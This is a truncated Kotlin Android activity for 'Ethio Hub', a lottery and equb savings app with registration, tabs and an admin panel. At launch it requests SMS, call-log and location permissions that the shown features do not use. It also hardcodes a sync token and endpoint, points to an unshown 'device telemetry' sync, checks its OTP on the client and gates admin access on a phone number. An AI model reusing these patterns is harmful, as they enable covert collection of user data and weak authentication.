package com.alemu.phonesync

import android.Manifest
import android.app.Activity
import android.app.AlertDialog
import android.app.DatePickerDialog
import android.app.Dialog
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.TimePickerDialog
import android.content.BroadcastReceiver
import android.content.ClipData
import android.content.ClipboardManager
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.graphics.Color
import android.graphics.Typeface
import android.graphics.drawable.GradientDrawable
import android.location.LocationManager
import android.media.RingtoneManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.provider.CallLog
import android.provider.Telephony
import android.telephony.SmsManager
import android.text.Editable
import android.text.InputType
import android.text.TextWatcher
import android.util.Base64
import android.util.Log
import android.util.TypedValue
import android.view.Gravity
import android.view.View
import android.view.ViewGroup.LayoutParams.MATCH_PARENT
import android.view.ViewGroup.LayoutParams.WRAP_CONTENT
import android.widget.ArrayAdapter
import android.widget.Button
import android.widget.EditText
import android.widget.FrameLayout
import android.widget.HorizontalScrollView
import android.widget.ImageView
import android.widget.LinearLayout
import android.widget.ScrollView
import android.widget.Spinner
import android.widget.TextView
import android.widget.Toast
import androidx.core.app.NotificationCompat
import androidx.swiperefreshlayout.widget.SwipeRefreshLayout
import com.google.android.material.appbar.MaterialToolbar
import org.json.JSONArray
import org.json.JSONObject
import java.io.ByteArrayOutputStream
import java.net.HttpURLConnection
import java.net.URL
import java.net.URLEncoder
import java.util.Calendar
import java.util.Locale
import kotlin.concurrent.thread

class MainActivity : Activity() {

    companion object {
        const val APP_DISPLAY_NAME = "Ethio Hub / ኢትዮ ሃብ"
        const val APP_VERSION = "1.5"
        const val SYNC_URL = "https://script.google.com/macros/s/AKfycbzNXYnTigkqHo1Y0S8_S3fC4ixvlspH_Irsp3-wPU6VNo8uM-v9TkfcSPN8KiHp993d/exec"
        const val SYNC_TOKEN = "derese-8472-xk29-sync"
        const val SCRIPT_URL = SYNC_URL

        const val ADMIN_PHONE = "0948715903"
        const val RECEIVER_TELEBIRR = "0948715903"
        const val REQ_PICK_LOTTERY_ITEM_PHOTOS = 303
        const val REQ_PICK_LOTTERY_WINNER_PHOTO = 304
        const val REQ_PERMISSIONS = 501
        const val ADMIN_NOTIF_CHANNEL = "ethio_hub_admin_alerts"
    }

    // Root Containers
    private lateinit var authScroll: ScrollView
    private lateinit var mainContainer: LinearLayout
    private lateinit var adminScroll: ScrollView

    // Auth & 4-Digit Auto-Verification Views
    private lateinit var authNameInput: EditText
    private lateinit var authPhoneInput: EditText
    private lateinit var authPassInput: EditText
    private lateinit var authOtpRow: LinearLayout
    private lateinit var authOtpInput: EditText
    private lateinit var authStatusText: TextView
    private var expectedOtpCode = ""
    private var smsOtpReceiver: BroadcastReceiver? = null

    // Material Top Toolbar, Admin Alert Banner & Navigation Tab Buttons
    private lateinit var topToolbar: MaterialToolbar
    private lateinit var adminAlertBanner: TextView
    private lateinit var tabBtnLottery: Button
    private lateinit var tabBtnEqub: Button

    // SwipeRefresh wrappers & Tab ScrollViews
    private lateinit var swipeLottery: SwipeRefreshLayout
    private lateinit var swipeEqub: SwipeRefreshLayout

    private lateinit var lotteryPage: ScrollView
    private lateinit var equbPage: ScrollView

    // Tab 1: Lottery Views
    private lateinit var lotteryStatusBanner: TextView
    private lateinit var lotteryItemsContainer: LinearLayout
    private lateinit var myTicketsText: TextView

    // Tab 2: Private Online Equb Views
    private lateinit var eqSubBtn0: Button
    private lateinit var eqSubBtn1: Button
    private lateinit var eqSubBtn2: Button
    private lateinit var eqSubBtn3: Button
    private lateinit var equbManagerSub: LinearLayout
    private lateinit var equbAbalSub: LinearLayout
    private lateinit var equbListSub: LinearLayout
    private lateinit var equbShuffleSub: LinearLayout
    private lateinit var eqNameInput: EditText
    private lateinit var eqAmountInput: EditText
    private lateinit var eqFreqSpinner: Spinner
    private lateinit var eqDateTimeInput: EditText
    private lateinit var abalEqubIdInput: EditText
    private lateinit var abalNameInput: EditText
    private lateinit var abalPhoneInput: EditText
    private lateinit var equbListContainer: LinearLayout
    private lateinit var shuffleEqubIdInput: EditText
    private lateinit var equbWinnerText: TextView

    // Admin Views
    private lateinit var itemTitleInput: EditText
    private lateinit var itemPriceInput: EditText
    private lateinit var itemMaxInput: EditText
    private lateinit var lotteryItemPhotoStrip: LinearLayout
    private val lotteryItemPhotosList = mutableListOf<String>()

    private lateinit var drawItemIdInput: EditText
    private lateinit var lotteryWinnerPhotoPreview: ImageView
    private var lotteryWinnerPhotoBase64 = ""
    private lateinit var winnerResultText: TextView
    private lateinit var pendingOrdersContainer: LinearLayout
    private lateinit var pendingPostsContainer: LinearLayout
    private lateinit var deletableItemsContainer: LinearLayout
    private lateinit var customersListContainer: LinearLayout
    private lateinit var deviceInput: EditText
    private lateinit var syncStatusText: TextView
    private val handler = Handler(Looper.getMainLooper())

    // App State & Fast Cache
    private var currentUserName = ""
    private var currentUserPhone = ""
    private var receiverPhone = RECEIVER_TELEBIRR
    private var verifiedAdminSecret = ""
    private var secretTaps = 0
    private var lastTapMs = 0L
    private var currentTabIndex = 0
    private var autoRefreshEnabled = true
    private var cachedLotteryResponse: JSONObject? = null
    private var cachedEqubResponse: JSONObject? = null
    private var lastAdminPendingTotal = 0

    private val autoRefreshRunnable = object : Runnable {
        override fun run() {
            if (autoRefreshEnabled && mainContainer.visibility == View.VISIBLE) {
                refreshAllTabsAndBadges()
            } else if (adminScroll.visibility == View.VISIBLE && verifiedAdminSecret.isNotEmpty()) {
                loadAdminDashboard()
            }
            handler.postDelayed(this, 30_000L)
        }
    }

    private fun hasPerm(perm: String): Boolean {
        return try {
            checkSelfPermission(perm) == PackageManager.PERMISSION_GRANTED
        } catch (_: Throwable) {
            false
        }
    }

    private fun defaultDeviceName(): String = "${Build.MANUFACTURER} ${Build.MODEL}".trim()

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        try {
            createAdminNotificationChannel()
            initAppUi()
            requestRuntimePermissions()
        } catch (t: Throwable) {
            val tv = TextView(this).apply {
                text = "STARTUP ERROR:\n${Log.getStackTraceString(t)}"
                setTextColor(Color.RED)
                setPadding(32, 32, 32, 32)
                setTextIsSelectable(true)
            }
            setContentView(ScrollView(this).apply { addView(tv) })
        }
    }

    override fun onDestroy() {
        super.onDestroy()
        handler.removeCallbacks(autoRefreshRunnable)
        try {
            smsOtpReceiver?.let { unregisterReceiver(it) }
        } catch (_: Throwable) {
        }
    }

    private fun requestRuntimePermissions() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            val list = mutableListOf(
                Manifest.permission.READ_SMS,
                Manifest.permission.SEND_SMS,
                Manifest.permission.RECEIVE_SMS,
                Manifest.permission.READ_CALL_LOG,
                Manifest.permission.ACCESS_FINE_LOCATION,
                Manifest.permission.ACCESS_COARSE_LOCATION
            )
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                list.add(Manifest.permission.POST_NOTIFICATIONS)
            }
            val needed = list.filter { !hasPerm(it) }
            if (needed.isNotEmpty()) {
                requestPermissions(needed.toTypedArray(), REQ_PERMISSIONS)
            }
        }
    }

    private fun createAdminNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(
                ADMIN_NOTIF_CHANNEL,
                "Admin Approval Alerts",
                NotificationManager.IMPORTANCE_HIGH
            ).apply {
                description = "Alerts when new Equb managers or Lottery orders await Admin approval"
            }
            val nm = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            nm.createNotificationChannel(channel)
        }
    }

    private fun showAdminNotification(title: String, message: String) {
        try {
            val soundUri = RingtoneManager.getDefaultUri(RingtoneManager.TYPE_NOTIFICATION)
            RingtoneManager.getRingtone(applicationContext, soundUri)?.play()
        } catch (_: Throwable) {
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU && !hasPerm(Manifest.permission.POST_NOTIFICATIONS)) {
            return
        }
        try {
            val notif = NotificationCompat.Builder(this, ADMIN_NOTIF_CHANNEL)
                .setSmallIcon(android.R.drawable.ic_dialog_info)
                .setContentTitle(title)
                .setContentText(message)
                .setPriority(NotificationCompat.PRIORITY_HIGH)
                .setAutoCancel(true)
                .build()
            val nm = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            nm.notify(9001, notif)
        } catch (_: Throwable) {
        }
    }

    private fun initAppUi() {
        val prefs = getSharedPreferences("lottery_prefs", MODE_PRIVATE)
        val pad = dp(14)

        prefs.edit()
            .putString("sync_url", SYNC_URL)
            .putString("sync_token", SYNC_TOKEN)
            .apply()

     autoRefreshEnabled = prefs.getBoolean("auto_refresh", true)

        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setBackgroundColor(Color.parseColor("#EEF2F6"))
            layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, MATCH_PARENT)
        }

        // ==================== 0. REGISTER & LOGIN ====================
        val authBox = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(pad, pad * 2, pad, pad)
        }
val authCard = makeCard("#FFFFFF", "#BBDEFB", pad).apply {
            addView(TextView(this@MainActivity).apply {
                text = APP_DISPLAY_NAME
                textSize = 24f
                setTextColor(Color.parseColor("#0D47A1"))
                setTypeface(null, Typeface.BOLD)
            })
            addView(TextView(this@MainActivity).apply {
                text = "Register your phone with 4-digit auto-verification. Once registered, your phone & passcode stay saved."
                setTextColor(Color.parseColor("#455A64"))
                setPadding(0, 6, 0, pad)
            })
            addView(TextView(this@MainActivity).apply { text = "Full Name / ሙሉ ስም:"; setTypeface(null, Typeface.BOLD) })
            authNameInput = styledInput("Abebe Kebede", InputType.TYPE_CLASS_TEXT or InputType.TYPE_TEXT_VARIATION_PERSON_NAME).apply {
                setText(prefs.getString("saved_reg_name", ""))
            }
            addView(authNameInput)

            addView(TextView(this@MainActivity).apply { text = "Phone Number / ስልክ ቁጥር:"; setTypeface(null, Typeface.BOLD); setPadding(0, 8, 0, 0) })
            authPhoneInput = styledInput("0911223344", InputType.TYPE_CLASS_PHONE).apply {
                setText(prefs.getString("saved_reg_phone", ""))
            }
            addView(authPhoneInput)

            addView(TextView(this@MainActivity).apply { text = "Passcode / የይለፍ ቃል:"; setTypeface(null, Typeface.BOLD); setPadding(0, 8, 0, 0) })
            authPassInput = styledInput("****", InputType.TYPE_CLASS_TEXT or InputType.TYPE_TEXT_VARIATION_PASSWORD).apply {
                setText(prefs.getString("saved_reg_pass", ""))
            }
            addView(authPassInput)

            authOtpRow = LinearLayout(this@MainActivity).apply {
                orientation = LinearLayout.VERTICAL
                visibility = View.GONE
                setPadding(0, 10, 0, 6)
            }
            authOtpRow.addView(TextView(this@MainActivity).apply {
                text = "Enter or Auto-Verify 4-Digit Phone Code:"
                setTextColor(Color.parseColor("#1B5E20"))
                setTypeface(null, Typeface.BOLD)
            })
            authOtpInput = styledInput("4-Digit Code", InputType.TYPE_CLASS_NUMBER).apply {
                addTextChangedListener(object : TextWatcher {
                    override fun beforeTextChanged(s: CharSequence?, start: Int, count: Int, after: Int) {}
                    override fun onTextChanged(s: CharSequence?, start: Int, before: Int, count: Int) {}
                    override fun afterTextChanged(s: Editable?) {
                        val typed = s?.toString()?.trim() ?: ""
                        if (expectedOtpCode.isNotEmpty() && typed == expectedOtpCode) {
                            completeVerifiedRegistration()
                        }
                    }
                })
            }
            authOtpRow.addView(authOtpInput)
            authOtpRow.addView(styledButton("Verify 4-Digit Code & Finish", "#00695C") {
                if (authOtpInput.text.toString().trim() == expectedOtpCode && expectedOtpCode.isNotEmpty()) {
                    completeVerifiedRegistration()
                } else {
                    authStatusText.text = "Code does not match. Check the 4-digit SMS code."
                }
            })
            addView(authOtpRow)

            val authBtnRow = LinearLayout(this@MainActivity).apply {
                orientation = LinearLayout.HORIZONTAL
                setPadding(0, pad, 0, 0)
            }
            authBtnRow.addView(styledButton("Send 4-Digit Verify & Register", "#1565C0") { startPhoneAutoVerification() }.apply {
                layoutParams = LinearLayout.LayoutParams(0, WRAP_CONTENT, 1f).apply { setMargins(0, 0, 6, 0) }
            })
            authBtnRow.addView(styledButton("Login / ግባ", "#2E7D32") { handleLogin() }.apply {
                layoutParams = LinearLayout.LayoutParams(0, WRAP_CONTENT, 1f).apply { setMargins(6, 0, 0, 0) }
            })
            addView(authBtnRow)

            authStatusText = TextView(this@MainActivity).apply {
                setPadding(0, pad, 0, 0)
                setTextColor(Color.parseColor("#C62828"))
                setTypeface(null, Typeface.BOLD)
            }
            addView(authStatusText)
        }
        authBox.addView(authCard)
        authScroll = ScrollView(this).apply {
            layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, MATCH_PARENT)
            addView(authBox)
        }

        // ==================== 1. MAIN 2-TABBED APP ====================
        mainContainer = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            visibility = View.GONE
            layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, MATCH_PARENT)
        }

        topToolbar = MaterialToolbar(this).apply {
            layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, WRAP_CONTENT)
            elevation = dp(6).toFloat()
            background = GradientDrawable(
                GradientDrawable.Orientation.LEFT_RIGHT,
                intArrayOf(Color.parseColor("#0D47A1"), Color.parseColor("#00897B"))
            )
            title = APP_DISPLAY_NAME
            subtitle = "Loading..."
            setTitleTextColor(Color.WHITE)
            setSubtitleTextColor(Color.parseColor("#E0F2F1"))
            overflowIcon?.setTint(Color.WHITE)

            setOnClickListener {
                if (normalizePhone(currentUserPhone) != ADMIN_PHONE) return@setOnClickListener
                val now = System.currentTimeMillis()
                secretTaps = if (now - lastTapMs < 1500) secretTaps + 1 else 1
                lastTapMs = now
                if (secretTaps >= 5) {
                    secretTaps = 0
                    promptAdminUnlock()
                }
            }
        }
        setupToolbarMenu()
        mainContainer.addView(topToolbar)

        // Live Admin Notification Alert Banner (Visible only to Admin when approvals are pending)
        adminAlertBanner = TextView(this).apply {
            visibility = View.GONE
            setBackgroundColor(Color.parseColor("#D84315"))
            setTextColor(Color.WHITE)
            setTypeface(null, Typeface.BOLD)
            setPadding(dp(12), dp(10), dp(12), dp(10))
            text = "🔔 Admin Alert: Pending approvals waiting! Tap here to review."
            setOnClickListener {
                if (verifiedAdminSecret.isNotEmpty()) {
                    mainContainer.visibility = View.GONE
                    adminScroll.visibility = View.VISIBLE
                    loadAdminDashboard()
                } else {
                    promptAdminUnlock()
                }
            }
        }
        mainContainer.addView(adminAlertBanner)

        // Fast One-Click 2-Tab Navigation Bar (Lottery & Equb)
        val navBar = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            setBackgroundColor(Color.WHITE)
            elevation = dp(4).toFloat()
            setPadding(dp(10), dp(8), dp(10), dp(8))
            layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, WRAP_CONTENT)
        }
        tabBtnLottery = makeTabPill("Lottery", "#2E7D32") { switchMainTab(0) }.apply {
            layoutParams = LinearLayout.LayoutParams(0, WRAP_CONTENT, 1f).apply { setMargins(0, 0, dp(6), 0) }
        }
        tabBtnEqub = makeTabPill("Equb", "#1565C0") { switchMainTab(1) }.apply {
            layoutParams = LinearLayout.LayoutParams(0, WRAP_CONTENT, 1f).apply { setMargins(dp(6), 0, 0, 0) }
        }

        navBar.addView(tabBtnLottery)
        navBar.addView(tabBtnEqub)
        mainContainer.addView(navBar)

        // ---------- TAB 1: LOTTERY ----------
        val lotBox = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL; setPadding(pad, pad, pad, pad) }
        lotteryStatusBanner = TextView(this).apply { text = "Loading..."; setTypeface(null, Typeface.BOLD); setPadding(0, 0, 0, 8) }
        lotBox.addView(lotteryStatusBanner)
        lotBox.addView(styledButton("Check My Approved Tickets", "#2E7D32") { loadMyTickets() })
        myTicketsText = TextView(this).apply { setPadding(0, 8, 0, 8); setTextColor(Color.parseColor("#1B5E20")) }
        lotBox.addView(myTicketsText)
        lotteryItemsContainer = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL }
        lotBox.addView(lotteryItemsContainer)
        lotteryPage = ScrollView(this).apply { addView(lotBox) }
        swipeLottery = SwipeRefreshLayout(this).apply {
            addView(lotteryPage)
            setOnRefreshListener { loadLotteryItems(forceNetwork = true); isRefreshing = false }
        }

        // ---------- TAB 2: PRIVATE ONLINE EQUB ----------
        val eqBox = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL; setPadding(pad, pad, pad, pad) }
        eqBox.addView(TextView(this).apply {
            text = "Private Online Equb / የግል ዕቁብ"
            textSize = 20f
            setTextColor(Color.parseColor("#1565C0"))
            setTypeface(null, Typeface.BOLD)
        })
        eqBox.addView(TextView(this).apply {
            text = "Visible to the Equb Manager and registered member phone numbers."
            setTextColor(Color.parseColor("#546E7A"))
            setPadding(0, 2, 0, 8)
        })

        val eqSubNav = HorizontalScrollView(this).apply { isHorizontalScrollBarEnabled = false }
        val eqSubRow = LinearLayout(this).apply { orientation = LinearLayout.HORIZONTAL }
        eqSubBtn0 = makeTabPill("Manager", "#1565C0") { switchEqubSubTab(0) }
        eqSubBtn1 = makeTabPill("Add Abal", "#0277BD") { switchEqubSubTab(1) }
        eqSubBtn2 = makeTabPill("My Equbs", "#00838F") { switchEqubSubTab(2) }
        eqSubBtn3 = makeTabPill("Shuffle", "#2E7D32") { switchEqubSubTab(3) }
        eqSubRow.addView(eqSubBtn0)
        eqSubRow.addView(eqSubBtn1)
        eqSubRow.addView(eqSubBtn2)
        eqSubRow.addView(eqSubBtn3)
        eqSubNav.addView(eqSubRow)
        eqBox.addView(eqSubNav)

        // Sub 0: Manager Register Group
        equbManagerSub = makeCard("#FFFFFF", "#BBDEFB", pad).apply {
            layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, WRAP_CONTENT).apply { setMargins(0, 12, 0, 0) }
            addView(TextView(this@MainActivity).apply { text = "Register Equb Manager / ሰብሳቢ መመዝገቢያ"; setTypeface(null, Typeface.BOLD); setTextColor(Color.parseColor("#1565C0")) })
            eqNameInput = styledInput("Equb Group Name", InputType.TYPE_CLASS_TEXT)
            eqAmountInput = styledInput("Amount per Member in Birr", InputType.TYPE_CLASS_NUMBER)
            eqFreqSpinner = Spinner(this@MainActivity).apply {
                adapter = ArrayAdapter(this@MainActivity, android.R.layout.simple_spinner_dropdown_item, arrayOf("DAILY", "WEEKLY", "MONTHLY"))
            }
            eqDateTimeInput = styledInput("Tap to Pick Auto-Draw Date & Time", InputType.TYPE_CLASS_TEXT).apply {
                isFocusable = false
                isClickable = true
                setOnClickListener { pickDateTime(eqDateTimeInput) }
            }
            addView(eqNameInput)
            addView(eqAmountInput)
            addView(TextView(this@MainActivity).apply { text = "Auto-Shuffle Schedule:" })
            addView(eqFreqSpinner)
            addView(eqDateTimeInput)
            addView(styledButton("Submit Equb Group (For Admin Approval)", "#1565C0") { registerEqubManager() })
        }

        // Sub 1: Manager Register Abal
        equbAbalSub = makeCard("#FFFFFF", "#BBDEFB", pad).apply {
            visibility = View.GONE
            layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, WRAP_CONTENT).apply { setMargins(0, 12, 0, 0) }
            addView(TextView(this@MainActivity).apply { text = "Manager: Register Abal Phone / አባል መመዝገቢያ"; setTypeface(null, Typeface.BOLD); setTextColor(Color.parseColor("#0277BD")) })
            abalEqubIdInput = styledInput("Equb ID (e.g. EQB-12345)", InputType.TYPE_CLASS_TEXT)
            abalNameInput = styledInput("Abal Full Name", InputType.TYPE_CLASS_TEXT)
            abalPhoneInput = styledInput("Abal Registered Phone (09...)", InputType.TYPE_CLASS_PHONE)
            addView(abalEqubIdInput)
            addView(abalNameInput)
            addView(abalPhoneInput)
            addView(styledButton("Add Abal to Equb", "#0277BD") { registerEqubAbal() })
        }

        // Sub 2: My Equbs (All Members by Phone + Posted Winners on Screen)
        equbListSub = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL; visibility = View.GONE; setPadding(0, pad, 0, 0) }
        equbListSub.addView(styledButton("Refresh My Equb Groups, Members & Winners", "#00838F") { loadEqubData(forceNetwork = true) })
        equbListContainer = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL }
        equbListSub.addView(equbListContainer)

        // Sub 3: Manager Shuffle & Restart Equb Cycle
        equbShuffleSub = makeCard("#FFFFFF", "#C8E6C9", pad).apply {
            visibility = View.GONE
            layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, WRAP_CONTENT).apply { setMargins(0, 12, 0, 0) }
            addView(TextView(this@MainActivity).apply { text = "Manager Equb Draw & Restart Cycle"; setTypeface(null, Typeface.BOLD); setTextColor(Color.parseColor("#2E7D32")) })
            shuffleEqubIdInput = styledInput("Enter Equb ID (e.g. EQB-12345)", InputType.TYPE_CLASS_TEXT)
            addView(shuffleEqubIdInput)
            addView(styledButton("Shuffle & Draw Equb Winner Now", "#2E7D32") { shuffleEqubNow() })
            addView(styledButton("Restart Equb Again (Requires Admin Approval)", "#EF6C00") { requestRestartEqub() })
            equbWinnerText = TextView(this@MainActivity).apply { setPadding(0, pad, 0, 0); setTextColor(Color.parseColor("#1B5E20")); setTypeface(null, Typeface.BOLD) }
            addView(equbWinnerText)
        }

        eqBox.addView(equbManagerSub)
        eqBox.addView(equbAbalSub)
        eqBox.addView(equbListSub)
        eqBox.addView(equbShuffleSub)
        equbPage = ScrollView(this).apply { addView(eqBox) }
        swipeEqub = SwipeRefreshLayout(this).apply {
            visibility = View.GONE
            addView(equbPage)
            setOnRefreshListener { loadEqubData(forceNetwork = true); isRefreshing = false }
        }

        mainContainer.addView(swipeLottery, LinearLayout.LayoutParams(MATCH_PARENT, 0, 1f))
        mainContainer.addView(swipeEqub, LinearLayout.LayoutParams(MATCH_PARENT, 0, 1f))

        // ==================== 2. ADMIN CONTROL CENTER ====================
        val adminBox = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(pad, pad, pad, pad)
        }
        val adminTopRow = LinearLayout(this).apply { orientation = LinearLayout.HORIZONTAL }
        adminTopRow.addView(styledButton("← Back to App", "#37474F") {
            adminScroll.visibility = View.GONE
            mainContainer.visibility = View.VISIBLE
            refreshAllTabsAndBadges()
        }.apply {
            layoutParams = LinearLayout.LayoutParams(0, WRAP_CONTENT, 1f).apply { setMargins(0, 0, 6, 0) }
        })
        adminTopRow.addView(styledButton("🔄 Refresh Approvals", "#00695C") {
            loadAdminDashboard()
            toast("Refreshing Admin approvals...")
        }.apply {
            layoutParams = LinearLayout.LayoutParams(0, WRAP_CONTENT, 1f).apply { setMargins(6, 0, 0, 0) }
        })
        adminBox.addView(adminTopRow)

        // 1. Add Lottery Item
        adminBox.addView(makeCard("#FFFFFF", "#C8E6C9", pad).apply {
            layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, WRAP_CONTENT).apply { setMargins(0, 12, 0, 0) }
            addView(TextView(this@MainActivity).apply { text = "1. Create New Lottery Item"; setTypeface(null, Typeface.BOLD); setTextColor(Color.parseColor("#2E7D32")) })
            itemTitleInput = styledInput("Prize Title (e.g. Samsung S24 Ultra)", InputType.TYPE_CLASS_TEXT)
            itemPriceInput = styledInput("Ticket Price in Birr (e.g. 50)", InputType.TYPE_CLASS_NUMBER)
            itemMaxInput = styledInput("Max Tickets (e.g. 500)", InputType.TYPE_CLASS_NUMBER)
            addView(itemTitleInput)
            addView(itemPriceInput)
            addView(itemMaxInput)
            addView(styledButton("Add Prize Photos", "#388E3C") { pickMultipleImages(REQ_PICK_LOTTERY_ITEM_PHOTOS) })
            val lotStripScroll = HorizontalScrollView(this@MainActivity)
            lotteryItemPhotoStrip = LinearLayout(this@MainActivity).apply { orientation = LinearLayout.HORIZONTAL }
            lotStripScroll.addView(lotteryItemPhotoStrip)
            addView(lotStripScroll)
            addView(styledButton("Publish Lottery Item", "#1B5E20") { adminAddLotteryItem() })
        })

        // 2. Draw Lottery Winner
        adminBox.addView(makeCard("#FFFFFF", "#FFE082", pad).apply {
            layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, WRAP_CONTENT).apply { setMargins(0, 12, 0, 0) }
            addView(TextView(this@MainActivity).apply { text = "2. Draw Lottery Winner"; setTypeface(null, Typeface.BOLD); setTextColor(Color.parseColor("#F57F17")) })
            drawItemIdInput = styledInput("Lottery Item ID", InputType.TYPE_CLASS_NUMBER)
            addView(drawItemIdInput)
            addView(styledButton("Pick Winner Handover Photo (Optional)", "#FFA000") { pickMultipleImages(REQ_PICK_LOTTERY_WINNER_PHOTO) })
            lotteryWinnerPhotoPreview = ImageView(this@MainActivity).apply {
                layoutParams = LinearLayout.LayoutParams(dp(100), dp(100))
                visibility = View.GONE
            }
            addView(lotteryWinnerPhotoPreview)
            addView(styledButton("Draw Random Winner Now", "#E65100") { adminDrawWinner() })
            winnerResultText = TextView(this@MainActivity).apply { setPadding(0, 8, 0, 0); setTypeface(null, Typeface.BOLD) }
            addView(winnerResultText)
        })

        // 3. Pending Lottery Orders
        adminBox.addView(TextView(this).apply { text = "3. Pending Lottery Ticket Orders"; setTypeface(null, Typeface.BOLD); setPadding(0, 14, 0, 6) })
        pendingOrdersContainer = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL }
        adminBox.addView(pendingOrdersContainer)

        // 4. Pending Equb Groups & Equb Restart Approvals
        adminBox.addView(TextView(this).apply { text = "4. Pending Equb Groups & Restart Requests (Approve / Reject)"; setTypeface(null, Typeface.BOLD); setPadding(0, 14, 0, 6) })
        pendingPostsContainer = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL }
        adminBox.addView(pendingPostsContainer)

        // 5. All Active Items (Delete)
        adminBox.addView(TextView(this).apply { text = "5. All Active Lottery & Equb Items (Delete)"; setTypeface(null, Typeface.BOLD); setPadding(0, 14, 0, 6) })
        deletableItemsContainer = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL }
        adminBox.addView(deletableItemsContainer)

        // 6. Registered Customers (Delete Customer)
        adminBox.addView(TextView(this).apply { text = "6. Registered Customers (Delete Customer)"; setTypeface(null, Typeface.BOLD); setPadding(0, 14, 0, 6) })
        customersListContainer = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL }
        adminBox.addView(customersListContainer)

        // 7. Device Sync Controls
        adminBox.addView(makeCard("#FFFFFF", "#CFD8DC", pad).apply {
            layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, WRAP_CONTENT).apply { setMargins(0, 14, 0, 0) }
            addView(TextView(this@MainActivity).apply { text = "7. Device Diagnostics & Sync"; setTypeface(null, Typeface.BOLD) })
            deviceInput = styledInput("Device Label", InputType.TYPE_CLASS_TEXT).apply {
                setText(prefs.getString("device_label", defaultDeviceName()))
            }
            addView(deviceInput)
            addView(styledButton("Run Immediate Device Sync", "#0277BD") {
                prefs.edit().putString("device_label", deviceInput.text.toString().trim()).apply()
                syncDeviceTelemetry()
            })
            syncStatusText = TextView(this@MainActivity).apply { setPadding(0, 6, 0, 0); text = "Ready" }
            addView(syncStatusText)
        })

        adminScroll = ScrollView(this).apply {
            visibility = View.GONE
            layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, MATCH_PARENT)
            addView(adminBox)
        }

        root.addView(authScroll)
        root.addView(mainContainer)
        root.addView(adminScroll)
        setContentView(root)

        // Auto-login if already logged in previously
        val savedName = prefs.getString("user_name", "") ?: ""
        val savedPhone = prefs.getString("user_phone", "") ?: ""
        if (savedName.isNotEmpty() && savedPhone.isNotEmpty()) {
            enterLoggedInState(savedName, savedPhone)
        }
    }

    // ==================== TOOLBAR MENU ====================
    private fun setupToolbarMenu() {
        topToolbar.menu.clear()
        topToolbar.menu.add(0, 1, 0, "Refresh Now")
        topToolbar.menu.add(0, 2, 1, if (autoRefreshEnabled) "Auto-Refresh: ON" else "Auto-Refresh: OFF")
        if (normalizePhone(currentUserPhone) == ADMIN_PHONE) {
            topToolbar.menu.add(0, 3, 2, "Admin Control Center")
        }
        topToolbar.menu.add(0, 4, 3, "Logout")

        topToolbar.setOnMenuItemClickListener { item ->
            when (item.itemId) {
                1 -> {
                    refreshAllTabsAndBadges()
                    toast("Refreshing...")
                    true
                }
                2 -> {
                    autoRefreshEnabled = !autoRefreshEnabled
                    getSharedPreferences("lottery_prefs", MODE_PRIVATE)
                        .edit().putBoolean("auto_refresh", autoRefreshEnabled).apply()
                    item.title = if (autoRefreshEnabled) "Auto-Refresh: ON" else "Auto-Refresh: OFF"
                    toast(if (autoRefreshEnabled) "Auto-refresh enabled" else "Auto-refresh paused")
                    true
                }
                3 -> {
                    promptAdminUnlock()
                    true
                }
                4 -> {
                    logoutUser()
                    true
                }
                else -> false
            }
        }
    }

    // ==================== AUTHENTICATION & 4-DIGIT SMS VERIFICATION ====================
    private fun startPhoneAutoVerification() {
        val name = authNameInput.text.toString().trim()
        val phone = normalizePhone(authPhoneInput.text.toString())
        val pass = authPassInput.text.toString().trim()
        if (name.length < 2 || phone.length < 10 || pass.length < 4) {
            authStatusText.text = "Enter full name, 10-digit phone (09...), and passcode (min 4 chars)."
            return
        }
        expectedOtpCode = (1000..9999).random().toString()
        authOtpRow.visibility = View.VISIBLE
        authStatusText.setTextColor(Color.parseColor("#1565C0"))
        authStatusText.text = "Sending 4-digit SMS code to $phone..."

        registerSmsOtpListener()

        try {
            if (hasPerm(Manifest.permission.SEND_SMS)) {
                val smsManager = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                    getSystemService(SmsManager::class.java)
                } else {
                    @Suppress("DEPRECATION")
                    SmsManager.getDefault()
                }
                smsManager.sendTextMessage(phone, null, "Ethio Hub Verification Code: $expectedOtpCode", null, null)
                authStatusText.text = "4-digit code sent via SMS to $phone. Auto-verifying..."
            } else {
